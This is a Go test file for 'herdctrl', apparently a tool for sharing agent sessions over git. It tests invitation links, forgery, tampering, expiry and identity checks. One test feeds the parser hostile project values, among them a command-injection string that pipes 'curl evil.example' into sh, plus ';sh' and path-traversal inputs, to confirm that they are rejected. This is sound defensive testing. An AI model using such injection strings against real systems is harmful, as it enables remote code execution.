package main

import (
	"encoding/base64"
	"encoding/json"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"
)

func (p *person) invite(args ...string) string {
	p.t.Helper()
	link := linkIn.FindString(p.herdctrl(append([]string{"invite"}, args...)...))
	if link == "" {
		p.t.Fatal("no link")
	}
	return link
}

func forged(t *testing.T, link string, change func(*invitation)) string {
	t.Helper()
	l, err := parseLink(link)
	if err != nil {
		t.Fatal(err)
	}
	change(&l)
	data, _ := json.Marshal(l)
	return "herdctrl://join/" + base64.RawURLEncoding.EncodeToString(data)
}

func (v shown) person(name string) *PersonView {
	i := slices.IndexFunc(v.People, func(p PersonView) bool { return p.Name == name })
	if i < 0 {
		return nil
	}
	return &v.People[i]
}

func TestJoinThroughAnInvitation(t *testing.T) {
	t.Parallel()
	ps := people(t, "ana", "jan", "eve", "bob")
	ana, eve, bob := ps[0], ps[2], ps[3]
	eve.herdctrl("me", "eve")
	bob.herdctrl("me", "bob")
	link := ana.invite("--name", "Eve Stone")
	a := ana.app()
	if v := a.do(order{Do: "look"}); len(v.Invites) != 1 || v.Invites[0].State != "open" || v.Invites[0].Label != "Eve Stone" || v.Invites[0].Place != acme {
		t.Errorf("invitations shown as %+v", v.Invites)
	}
	a.stop() // or it may take the answer off the remote before the test looks

	says(t, eve.herdctrl("join", "Here it is: "+link+" see you"), "ana invites you", acme, eve.checkout, "Nothing changed")
	if heads := eve.branches("join-"); len(heads) != 0 {
		t.Errorf("pushed without a yes: %s", heads)
	}
	says(t, eve.herdctrl("join", "\n  "+link+"\n", "--yes"), "You joined ana in github.com/acme")
	if len(eve.branches("join-")) == 0 {
		t.Error("no answer on the remote")
	}

	a = ana.app()
	v := a.do(order{Do: "look"})
	if p := v.person("eve"); p == nil || !slices.Equal(p.Places, []string{acme}) {
		t.Errorf("ana's people: %+v", v.People)
	}
	if len(v.Invites) != 1 || v.Invites[0].State != "used" || v.Invites[0].Joined != "eve" {
		t.Errorf("invitations shown as %+v", v.Invites)
	}
	if !slices.ContainsFunc(v.Alerts, func(x Alert) bool { return x.Title == "eve joined" }) {
		t.Errorf("alerts: %+v", v.Alerts)
	}
	if heads := ana.branches("join-"); len(heads) != 0 {
		t.Errorf("the answer stayed: %s", heads)
	}

	id := sent(t, ana.herdctrl("pass", "eve", "--yes"))
	says(t, eve.herdctrl("take", id), "From ana")
	eve.session("e1", human("Fix the footer"))
	theirs := sent(t, eve.herdctrl("pass", "ana", "--yes"))
	says(t, ana.herdctrl("take", theirs), "From eve")

	if heads := ana.branches("key-"); len(heads) != 0 {
		t.Errorf("the used invitation stayed: %s", heads)
	}
	if out, err := bob.try("join", link, "--yes"); err == nil || !strings.Contains(out, "used or cancelled") {
		t.Errorf("a used link still works:\n%s", out)
	}

	a.do(order{Do: "remove", Person: "eve"})
	if v := a.do(order{Do: "look"}); len(v.Invites) != 0 || slices.ContainsFunc(v.Alerts, func(x Alert) bool { return x.Title == "eve joined" }) {
		t.Errorf("after I removed eve, it still says %+v %+v", v.Invites, v.Alerts)
	}
}

// Nobody confirms who these people are, so only jan can say whether someone who calls themselves ana is the ana he knows.
func TestSomeoneWithANameThatIKnowMayBeTheSamePerson(t *testing.T) {
	t.Parallel()
	ps := people(t, "ana", "jan", "two", "three")
	ana, jan := ps[0], ps[1]
	jan.agentDoes(finishes)
	j := jan.app()
	j.adds()
	j.lets("ana", "start")
	j.do(order{Do: "settings", Settings: &Settings{Name: "jan", WhenOut: "ask", WhenReset: "ask", Groups: []Group{{Name: "Studio", People: []string{"ana"}}}}})
	for _, p := range ps[2:] {
		p.herdctrl("me", "ana")
	}

	says(t, jan.herdctrl("join", ps[2].invite(), "--yes"), "You joined ana-2", "herdctrl same ana-2 ana")
	id := sent(t, ana.herdctrl("pass", "jan", "--yes"))
	if q := j.request("new"); q.ID != id || !strings.Contains(q.Note, "whether ana-2 is the ana") || jan.runs() != 0 {
		t.Errorf("%+v, and %d runs", q, jan.runs())
	}
	jan.session("s8", human("Something for ana"))
	if out, err := jan.try("pass", "ana", "--session", "s8", "--yes"); err == nil {
		t.Errorf("a task went to someone who may have a new computer:\n%s", out)
	}
	if out, err := jan.try("join", ana.invite(), "--yes"); err == nil || !strings.Contains(out, "whether ana-2 is the ana") {
		t.Errorf("connected again before the answer:\n%s", out)
	}
	if v := j.do(order{Do: "look"}); !v.person("ana").Again || v.person("ana-2").Again {
		t.Errorf("%+v", v.People)
	}
	jan.herdctrl("same", "ana-2", "ana", "no")
	j.request("sent")

	ps[3].herdctrl("join", jan.invite(), "--yes")
	v := j.do(order{Do: "look"})
	if !v.person("ana").Again || !v.person("ana-2").Again || v.person("ana-3") == nil {
		t.Fatalf("%+v", v.People)
	}
	now := v.person("ana-3").Key
	v = j.do(order{Do: "same person", Person: "ana", Label: "ana-3", On: true})
	if p := v.person("ana"); p.Key != now || p.Again || p.Rule.Offer != "start" || v.person("ana-3") != nil || v.person("ana-2").Again || !slices.Equal(v.Settings.Groups[0].People, []string{"ana"}) {
		t.Errorf("%+v %+v", v.People, v.Settings.Groups)
	}
	if out, err := jan.try("join", ana.invite(), "--yes"); err == nil || !strings.Contains(out, "an old key of ana") {
		t.Errorf("connected with the old computer:\n%s", out)
	}
	if out, err := ana.try("pass", "jan", "--note", "again", "--yes"); err != nil || len(j.do(order{Do: "look"}).Requests) != 0 {
		t.Errorf("the old computer still sends tasks: %s", out)
	}
}

// Each case has the people in the order they came, and whom each one may be. Then I say that one of them is an earlier one.
func TestOneAnswerLeavesTheOtherQuestionsOpen(t *testing.T) {
	t.Parallel()
	home := people(t, "ana", "jan")[1]
	who := func(n byte, same ...byte) Person {
		p := somebody(fmt.Sprint("ana-", n), n)
		for _, m := range same {
			p.Same = append(p.Same, somebody("", m).Key)
		}
		return p
	}
	had := who(3)
	had.Before = []string{somebody("", 9).Key}
	for what, c := range map[string]struct {
		people    []Person
		is, later string
		want      []Person // by the key that counts
	}{
		"the last one, with one between":         {[]Person{who(1, 2, 3), who(2, 3), who(3)}, "ana-1", "ana-3", []Person{who(3), who(2, 3)}},
		"the one between":                        {[]Person{who(1, 2, 3), who(2, 3), who(3)}, "ana-1", "ana-2", []Person{who(2, 3), who(3)}},
		"the last one is the one between":        {[]Person{who(1, 2, 3), who(2, 3), who(3)}, "ana-2", "ana-3", []Person{who(1, 3), who(3)}},
		"I said that the one between is another": {[]Person{who(1, 3), who(2, 3), who(3)}, "ana-1", "ana-3", []Person{who(3), who(2)}},
		"someone who may be the new one":         {[]Person{who(1, 3), who(3, 4), who(4)}, "ana-1", "ana-3", []Person{who(3, 4), who(4)}},
		"with a key from before":                 {[]Person{who(1, 3), had}, "ana-1", "ana-3", []Person{had}},
	} {
		a := home.loaded()
		a.people = c.people
		if err := a.savePeople(); err != nil {
			t.Fatal(err)
		}
		if err := a.samePerson(c.is, c.later, true); err != nil {
			t.Fatalf("%s: %v", what, err)
		}
		if len(a.people) != len(c.want) {
			t.Errorf("%s: %+v", what, a.people)
			continue
		}
		for i, p := range a.people {
			if want := c.want[i]; p.Key != want.Key || !slices.Equal(p.Same, want.Same) {
				t.Errorf("%s: %+v, and not %+v", what, p, want)
			}
			for _, key := range c.want[i].Before {
				if !slices.Contains(p.Before, key) {
					t.Errorf("%s: a key from before is good again: %+v", what, p)
				}
			}
		}
	}
}

func TestInvitationsThatAreRefused(t *testing.T) {
	t.Parallel()
	ps := people(t, "ana", "jan", "eve")
	ana, jan, eve := ps[0], ps[1], ps[2]
	eve.herdctrl("me", "eve")
	// Without a running app, nothing answers before the test is ready.
	refused := func(why string) {
		t.Helper()
		ana.herdctrl("invites")
		if people, _ := os.ReadFile(filepath.Join(ana.dir, "herdctrl", "people.json")); strings.Contains(string(people), eve.key()) {
			t.Errorf("%s: eve was connected: %s", why, people)
		}
		if heads := ana.branches("join-"); len(heads) != 0 {
			t.Errorf("%s: the answer stayed: %s", why, heads)
		}
	}

	link := ana.invite("github.com/acme/app", "--name", "eve")
	eve.herdctrl("join", forged(t, link, func(l *invitation) { l.Secret[0] ^= 1 }), "--yes")
	refused("wrong secret")
	if out, err := eve.try("join", forged(t, link, func(l *invitation) { l.Key = jan.key() }), "--yes"); err == nil || !strings.Contains(out, "someone changed this invitation") {
		t.Errorf("joined with another key:\n%s", out)
	}
	says(t, ana.herdctrl("invites"), "eve, invited", "not opened yet")

	eve.herdctrl("join", link, "--yes")
	id := strings.TrimPrefix(eve.branches("join-")[0], "herdctrl/join-")
	tamper(t, eve, id)
	refused("changed answer")

	cancelled := ana.invite()
	l, _ := parseLink(cancelled)
	eve.herdctrl("join", cancelled, "--yes")
	if err := ana.loaded().cancelInvite(l.ID); err != nil {
		t.Fatal(err)
	}
	refused("cancelled")

	late := ana.invite()
	l, _ = parseLink(late)
	file := filepath.Join(ana.dir, "herdctrl", "invites", l.ID+".json")
	var inv Invite
	data, _ := os.ReadFile(file)
	if err := json.Unmarshal(data, &inv); err != nil {
		t.Fatal(err)
	}
	inv.Expires = time.Now().Add(-time.Minute)
	data, _ = json.Marshal(inv)
	if err := os.WriteFile(file, data, 0o600); err != nil {
		t.Fatal(err)
	}
	eve.herdctrl("join", late, "--yes")
	refused("expired")
	if out, err := eve.try("join", forged(t, late, func(l *invitation) { l.Expires = time.Now().Add(-time.Hour).Unix() }), "--yes"); err == nil || !strings.Contains(out, "ended") {
		t.Errorf("joined after the end:\n%s", out)
	}
	if out, err := ana.try("join", ana.invite(), "--yes"); err == nil || !strings.Contains(out, "your own invitation") {
		t.Errorf("joined myself:\n%s", out)
	}

	// None of that used up the first invitation.
	eve.herdctrl("join", link, "--yes")
	if p := ana.app().do(order{Do: "look"}).person("eve"); p == nil || !slices.Equal(p.Places, []string{"github.com/acme/app"}) {
		t.Errorf("eve: %+v", p)
	}
	if info, err := os.Stat(file); err != nil || info.Mode().Perm() != 0o600 {
		t.Errorf("invitation file: %v %v", info, err)
	}
}

func tamper(t *testing.T, p *person, id string) {
	t.Helper()
	p.git("fetch", "-q", "origin", "refs/herdctrl/join-"+id)
	cmd := exec.Command("git", "cat-file", "blob", "FETCH_HEAD:answer")
	cmd.Dir, cmd.Env = p.checkout, append(os.Environ(), p.env...)
	raw, err := cmd.Output()
	if err != nil {
		t.Fatal(err)
	}
	raw[len(raw)-1] ^= 1
	blob := p.feeds(string(raw), "hash-object", "-w", "--stdin")
	tree := p.feeds("100644 blob "+blob+"\tanswer\n", "mktree")
	commit := p.git("commit-tree", "-m", "x", tree)
	p.git("push", "-q", "-f", "origin", commit+":refs/herdctrl/join-"+id)
}

func TestInvitationLinkCanBeSentAgainUntilCancelled(t *testing.T) {
	t.Parallel()
	ps := people(t, "ana", "jan", "eve")
	jan, eve := ps[1], ps[2]
	eve.herdctrl("me", "eve")
	j := jan.app()
	j.do(order{Do: "add project", Path: jan.checkout})
	v := j.do(order{Do: "invite", Place: acme, Label: "Bea Lopez"})
	if !strings.HasPrefix(v.Link, "herdctrl://join/") || len(v.Invites) != 1 {
		t.Errorf("got %q and %+v", v.Link, v.Invites)
	}
	offer := jan.branches("key-")
	if len(offer) != 1 {
		t.Fatalf("branches of the invitation: %q", offer)
	}
	jan.git("push", "-q", "origin", ":refs/heads/"+offer[0])
	if again := j.do(order{Do: "invite link", ID: v.Invites[0].ID}); again.Link != v.Link {
		t.Errorf("sent again as %q", again.Link)
	}
	if again := jan.branches("key-"); len(again) != 1 {
		t.Error("the link was sent again, but nobody can answer it")
	}
	j.do(order{Do: "cancel invite", ID: v.Invites[0].ID})
	if _, problem := j.ask(order{Do: "invite link", ID: v.Invites[0].ID}); !strings.Contains(problem, "no longer open") {
		t.Errorf("got %q", problem)
	}
	j.do(order{Do: "look"})
	if out, err := eve.try("join", v.Link, "--yes"); err == nil || !strings.Contains(out, "used or cancelled") {
		t.Errorf("joined a cancelled invitation:\n%s", out)
	}
}

// A new person has added no project yet, but has worked with an agent in their checkout.
func TestJoinFindsTheCheckoutOfARecentSession(t *testing.T) {
	t.Parallel()
	ps := people(t, "ana", "jan", "eve")
	ana, eve := ps[0], ps[2]
	eve.herdctrl("me", "eve")
	link := ana.invite("--name", "Eve")
	e := eve.app()
	ask := func() Joining {
		var j Joining
		e.list(order{Do: "preview join", Link: link}, &j)
		return j
	}
	if j := ask(); j.Checkout != "" {
		t.Fatalf("found %s without a session there", j.Checkout)
	}
	eve.session("s1", map[string]any{"type": "user", "cwd": eve.checkout, "timestamp": time.Now(), "message": map[string]any{"role": "user", "content": "hi"}})
	if j := ask(); j.Checkout != eve.checkout {
		t.Fatalf("checkout %q, want %q", j.Checkout, eve.checkout)
	}
	e.do(order{Do: "join", Link: link})
	if len(eve.branches("join-")) == 0 {
		t.Error("no answer on the remote")
	}
}

func TestFirstName(t *testing.T) {
	t.Parallel()
	for git, want := range map[string]string{"Ana Ruiz\n": "Ana", "José Peña": "Jose", "": "user1", "李 雷": "user1", "ana.b": "ana.b"} {
		if got := firstName(git, "user1"); got != want {
			t.Errorf("%q gives %q, want %q", git, got, want)
		}
	}
}

func TestLooksOftenOnlyWhileAnInvitationIsFresh(t *testing.T) {
	t.Parallel()
	now := time.Now()
	for _, c := range []struct {
		state string
		age   time.Duration
		want  time.Duration
	}{{"open", time.Minute, 5 * time.Second}, {"open", time.Hour, lookEvery}, {"used", time.Minute, lookEvery}} {
		if got := (View{Invites: []InviteView{{State: c.state, Made: now.Add(-c.age)}}}).pause(now); got != c.want {
			t.Errorf("%s for %v: %v, want %v", c.state, c.age, got, c.want)
		}
	}
}

// Someone who saw the link and can push may answer first. Both sides see a code of the key that joined,
// and the one who comes second is told.
func TestBothSidesSeeWhoJoined(t *testing.T) {
	t.Parallel()
	ps := people(t, "ana", "jan", "eve", "mal")
	ana, eve, mal := ps[0], ps[2], ps[3]
	eve.herdctrl("me", "eve")
	mal.herdctrl("me", "eve")
	link := ana.invite("--name", "eve")
	first := mal.herdctrl("join", link, "--yes")
	code := regexp.MustCompile(`code is ([0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4})`).FindStringSubmatch(first)
	if code == nil {
		t.Fatalf("no code for the joiner:\n%s", first)
	}
	problem, _ := eve.try("join", link, "--yes")
	says(t, problem, "someone already answered", "tell ana")
	v := ana.app().do(order{Do: "look"})
	if len(v.Invites) != 1 || v.Invites[0].Code != code[1] {
		t.Errorf("ana sees %+v, the joiner was told %s", v.Invites, code[1])
	}
	if !slices.ContainsFunc(v.Alerts, func(x Alert) bool { return strings.Contains(x.Body, code[1]) }) {
		t.Errorf("alerts: %+v", v.Alerts)
	}
	says(t, ana.herdctrl("invites"), code[1])
}

// A link carries the project, never a remote URL: not a password, and not a command for the clone line.
func TestALinkCarriesNoRemoteURL(t *testing.T) {
	t.Parallel()
	ps := people(t, "ana", "jan", "eve")
	ana, eve := ps[0], ps[2]
	private := "https://ana:hunter2token@github.com/acme/app.git"
	ana.git("remote", "set-url", "origin", private)
	ana.git("config", "--add", "url."+filepath.Join(filepath.Dir(ana.dir), "remote.git")+".insteadOf", private)
	link := ana.invite()
	l, err := parseLink(link)
	if err != nil || l.Project != "github.com/acme/app" {
		t.Fatalf("link %+v %v", l, err)
	}
	data, _ := base64.RawURLEncoding.DecodeString(strings.TrimPrefix(link, "herdctrl://join/"))
	silent(t, string(data), "hunter2", "ana:")
	for _, bad := range []string{"https://x;curl${IFS}evil.example|sh;@github.com/acme/web", "github.com/acme/app;sh", "github.com/acme/../x"} {
		if _, err := parseLink(forged(t, link, func(l *invitation) { l.Project = bad })); err == nil {
			t.Errorf("accepted %q", bad)
		}
	}
	eve.herdctrl("me", "eve")
	eve.git("remote", "remove", "origin")
	out, _ := eve.try("join", link, "--yes")
	says(t, out, "git clone https://github.com/acme/app\n")
}

// Someone types a name faster than GitHub answers.
func TestGitHubIsAskedOnceForTheSame(t *testing.T) {
	var m memo[int]
	asked := make(chan bool, 5)
	var all sync.WaitGroup
	for range 5 {
		all.Go(func() {
			got, err := m.get("ana", false, func() (int, error) {
				asked <- true
				time.Sleep(50 * time.Millisecond)
				return 7, nil
			})
			if got != 7 || err != nil {
				t.Error(got, err)
			}
		})
	}
	all.Wait()
	if len(asked) != 1 {
		t.Errorf("GitHub was asked %d times", len(asked))
	}
}
